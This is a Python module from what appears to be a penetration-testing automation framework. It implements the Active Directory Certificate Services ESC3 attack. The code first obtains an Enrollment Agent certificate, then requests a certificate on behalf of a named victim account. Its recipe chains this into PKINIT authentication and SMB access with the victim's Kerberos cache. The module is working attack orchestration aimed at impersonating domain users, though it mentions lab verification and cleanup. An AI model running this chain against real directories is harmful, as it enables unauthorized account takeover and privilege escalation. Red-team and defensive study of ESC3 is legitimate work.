"""ADCS-ESC3: Enrollment Agent certificate -> on-behalf-of victim certificate.

GOAD proved that the first ``req -template <template>`` issues an Enrollment
Agent cert for the operator. Second ``req -template <on_behalf_template> -pfx
<agent.pfx> -on-behalf-of '<DOMAIN>\\<victim>'`` issues the victim cert, subject
to enrollment-agent restrictions. Both requests are assumed to emit ESC1's
issuance / saved-PFX / serial markers (see ``_adcs_request_common``). The extra
request flags and markers were proved on 2026-11-29. Missing markers stop the
chain honestly. Both PFXs and the victim cache share one cleanup obligation.
"""
from .. import netresolve
from ..recommend import ParamSpec
from ._adcs_request_common import ADCSRequestExecutor


class ADCSESC3Executor(ADCSRequestExecutor):
    technique = "ADCS-ESC3"
    verified_recipe = True
    template_default = "ESC3"
    template_description = "Enrollment Agent template used for the first certificate."
    recipe_ref = ("GOAD-verified ADCS-ESC3: req Enrollment Agent -> req -pfx <EA> "
                  "-on-behalf-of <DOMAIN\\victim> -> auth (PKINIT) -> nxc smb --use-kcache; "
                  "verified destruction of both issued PFXs and the cache")

    def param_specs(self, ctx, finding):
        return super().param_specs(ctx, finding) + [ParamSpec(
            name="on_behalf_template", kind="free",
            description="Template permitting Enrollment Agent requests for the victim.",
            recommended=(finding.entity or {}).get("on_behalf_template") or "User",
            rationale="User is the conventional agent-enrollable authentication template; "
                      "override for the CA's agent restrictions.")]

    def _requests(self, cfg, v):
        victim = v["impersonate"]
        if "\\" not in victim:
            account, _, realm = victim.partition("@")
            requested_realm = (netresolve.netbios(cfg) if not realm or
                               realm.lower() == cfg.domain.lower() else realm)
            victim = f"{requested_realm}\\{account}"
        return [
            ("enrollment_agent_request", v["template"], [], cfg.username or "cert"),
            ("cert_request", v["on_behalf_template"],
             ["-on-behalf-of", victim, "-pfx", "<enrollment-agent-pfx>"], v["impersonate"]),
        ]
